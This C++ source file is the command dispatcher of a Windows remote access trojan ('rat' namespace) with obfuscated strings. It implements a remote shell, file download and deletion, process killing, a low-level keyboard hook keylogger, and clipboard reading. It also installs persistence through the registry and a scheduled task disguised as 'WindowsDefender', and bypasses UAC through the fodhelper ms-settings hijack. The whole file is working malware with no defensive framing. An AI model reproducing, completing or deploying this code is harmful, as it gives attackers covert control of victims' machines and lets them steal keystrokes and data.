#include "commands.hpp"
#include "../stealer/screenshot.hpp"
#include "../util/persist.hpp"
#include "../util/xstr.hpp"
#include <windows.h>
#include <tlhelp32.h>
#include <filesystem>
#include <fstream>
#include <sstream>
#include <iomanip>
#include <thread>
#include <atomic>
#include <mutex>
#include <curl/curl.h>

namespace fs = std::filesystem;

namespace rat {

static std::atomic<bool>  kl_run{false};
static std::mutex         kl_mtx;
static std::string        kl_buf;
static HHOOK              kl_hook = nullptr;

static LRESULT CALLBACK kl_proc(int code, WPARAM wp, LPARAM lp) {
    if (code == HC_ACTION && wp == WM_KEYDOWN) {
        auto* kb = reinterpret_cast<KBDLLHOOKSTRUCT*>(lp);
        char buf[8]={}; BYTE state[256]={};
        GetKeyboardState(state);
        int len = ToAscii(kb->vkCode, kb->scanCode, state,
                          reinterpret_cast<WORD*>(buf), 0);
        if (len > 0) { std::lock_guard<std::mutex> lg(kl_mtx); kl_buf.append(buf,len); }
    }
    return CallNextHookEx(nullptr, code, wp, lp);
}

static void kl_thread() {
    kl_hook = SetWindowsHookExA(WH_KEYBOARD_LL, kl_proc,
                                 GetModuleHandleA(nullptr), 0);
    MSG msg;
    while (kl_run && GetMessage(&msg,nullptr,0,0)) {
        TranslateMessage(&msg); DispatchMessage(&msg);
    }
    UnhookWindowsHookEx(kl_hook); kl_hook=nullptr;
}

static CommandResult shell(const std::string& args) {
    std::string cmd = XS("cmd.exe /c ") + args + XS(" 2>&1");
    FILE* p = _popen(cmd.c_str(),"r");
    if (!p) return {false,XS("popen failed")};
    std::string out; char buf[4096];
    while (fgets(buf,sizeof(buf),p)) out+=buf;
    _pclose(p);
    return {true, out.empty()?XS("(no output)"):out};
}

CommandResult dispatch(const std::string& cmd) {
    if (cmd.empty() || cmd[0]!='!') return {false,XS("Not a command")};
    std::istringstream ss(cmd.substr(1));
    std::string verb; ss>>verb;
    std::string rest; std::getline(ss,rest);
    if (!rest.empty()&&rest[0]==' ') rest=rest.substr(1);

    if (verb==XS("shell"))    return shell(rest);

    if (verb==XS("download")) {
        if (!fs::exists(rest)) return {false,XS("Not found: ")+rest};
        return {true,"",rest};
    }

    if (verb==XS("screenshot")) {
        std::string p = stealer::take_screenshot();
        return {!p.empty(), p.empty()?XS("Failed"):"ok", p};
    }

    if (verb==XS("ls")) {
        std::string target = rest.empty()?".":rest;
        std::ostringstream o; std::error_code ec;
        for (auto& e : fs::directory_iterator(target,ec))
            o<<(e.is_directory()?XS("[D] "):XS("[F] "))
             <<e.path().filename().string()<<"\n";
        return {!ec, o.str().empty()?XS("(empty)"):o.str()};
    }

    if (verb==XS("cd")) {
        std::error_code ec; fs::current_path(rest,ec);
        return {!ec, ec?ec.message():XS("CWD: ")+fs::current_path().string()};
    }

    if (verb==XS("rm")) {
        std::error_code ec; fs::remove_all(rest,ec);
        return {!ec, ec?ec.message():XS("Deleted: ")+rest};
    }

    if (verb==XS("ps")) {
        HANDLE snap=CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS,0);
        if(snap==INVALID_HANDLE_VALUE) return {false,XS("Snapshot failed")};
        std::ostringstream o; PROCESSENTRY32 pe; pe.dwSize=sizeof(pe);
        if(Process32First(snap,&pe)) do {
            o<<std::setw(6)<<pe.th32ProcessID<<" "<<pe.szExeFile<<"\n";
        } while(Process32Next(snap,&pe));
        CloseHandle(snap);
        return {true,o.str()};
    }

    if (verb==XS("kill")) {
        DWORD pid=std::stoul(rest);
        HANDLE h=OpenProcess(PROCESS_TERMINATE,FALSE,pid);
        if(!h) return {false,XS("Cannot open ")+rest};
        bool ok=TerminateProcess(h,1)!=0;
        CloseHandle(h);
        return {ok, ok?XS("Killed ")+rest:XS("Failed")};
    }

    if (verb==XS("keylog")) {
        if (rest==XS("start")) {
            if (kl_run) return {false,XS("Already running")};
            kl_run=true; {std::lock_guard<std::mutex> lg(kl_mtx);kl_buf.clear();}
            std::thread(kl_thread).detach();
            return {true,XS("Keylogger started")};
        }
        if (rest==XS("stop")) {
            if(!kl_run) return {false,XS("Not running")};
            kl_run=false;
            return {true,XS("Keylogger stopped")};
        }
        if (rest==XS("dump")) {
            std::lock_guard<std::mutex> lg(kl_mtx);
            std::string out=kl_buf; kl_buf.clear();
            return {true, out.empty()?XS("(nothing)"):out};
        }
        return {false,XS("Usage: !keylog start|stop|dump")};
    }

    if (verb==XS("persist")) {
        char self[MAX_PATH]; GetModuleFileNameA(nullptr,self,MAX_PATH);
        bool ok = persist::add_registry_run(XS("WindowsDefender"),self);
        ok |= persist::add_scheduled_task(XS("WindowsDefender"),self);
        return {ok, ok?XS("Persistence installed"):XS("Failed")};
    }

    if (verb==XS("elevate")) {
        char self[MAX_PATH]; GetModuleFileNameA(nullptr,self,MAX_PATH);
        HKEY hk;
        std::string rp=XS("Software\\Classes\\ms-settings\\shell\\open\\command");
        RegCreateKeyExA(HKEY_CURRENT_USER,rp.c_str(),0,nullptr,
                        REG_OPTION_NON_VOLATILE,KEY_WRITE,nullptr,&hk,nullptr);
        RegSetValueExA(hk,nullptr,0,REG_SZ,
                       reinterpret_cast<const BYTE*>(self),strlen(self)+1);
        std::string de=XS("DelegateExecute");
        RegSetValueExA(hk,de.c_str(),0,REG_SZ,
                       reinterpret_cast<const BYTE*>(""),1);
        RegCloseKey(hk);
        ShellExecuteA(nullptr,XS("open").c_str(),
                      XS("C:\\Windows\\System32\\fodhelper.exe").c_str(),
                      nullptr,nullptr,SW_HIDE);
        Sleep(2000);
        RegDeleteKeyA(HKEY_CURRENT_USER,rp.c_str());
        return {true,XS("UAC bypass attempted")};
    }

    if (verb==XS("msgbox")) {
        std::string msg = rest;
        std::thread t([msg](){
            MessageBoxA(nullptr, msg.c_str(),
                        XS("System").c_str(),
                        MB_OK|MB_ICONINFORMATION);
        });
        t.detach();
        return {true,XS("Shown")};
    }

    if (verb==XS("open")) {
        ShellExecuteA(nullptr,XS("open").c_str(),rest.c_str(),
                      nullptr,nullptr,SW_SHOWNORMAL);
        return {true,XS("Opened: ")+rest};
    }

    if (verb==XS("clip")) {
        std::istringstream clip_ss(rest);
        std::string sub; clip_ss>>sub;
        std::string text; std::getline(clip_ss,text);
        if(!text.empty()&&text[0]==' ') text=text.substr(1);
        if (sub==XS("get")) {
            if(!OpenClipboard(nullptr)) return {false,XS("Failed")};
            HANDLE h=GetClipboardData(CF_TEXT);
            if(!h){CloseClipboard();return {false,XS("Empty")};}
            std::string out(static_cast<char*>(GlobalLock(h)));
            GlobalUnlock(h); CloseClipboard();
            return {true,out};
        }
        if (sub==XS("set")) {
            HGLOBAL m=GlobalAlloc(GMEM_MOVEABLE,text.size()+1);
            memcpy(GlobalLock(m),text.c_str(),text.size()+1);
            GlobalUnlock(m);
            OpenClipboard(nullptr); EmptyClipboard();
            SetClipboardData(CF_TEXT,m); CloseClipboard();
            return {true,XS("Set")};
        }
        return {false,XS("Usage: !clip get|set <text>")};
    }

    if (verb==XS("exit")) ExitProcess(0);

    if (verb==XS("help")) return {true,
        XS("!shell <cmd>\n!download <path>\n!screenshot\n")
        XS("!ls [path]\n!cd <path>\n!rm <path>\n")
        XS("!ps\n!kill <pid>\n!keylog start|stop|dump\n")
        XS("!persist\n!elevate\n!msgbox <text>\n")
        XS("!open <path>\n!clip get|set <text>\n!exit")};

    return {false,XS("Unknown. Send !help")};
}

} // namespace rat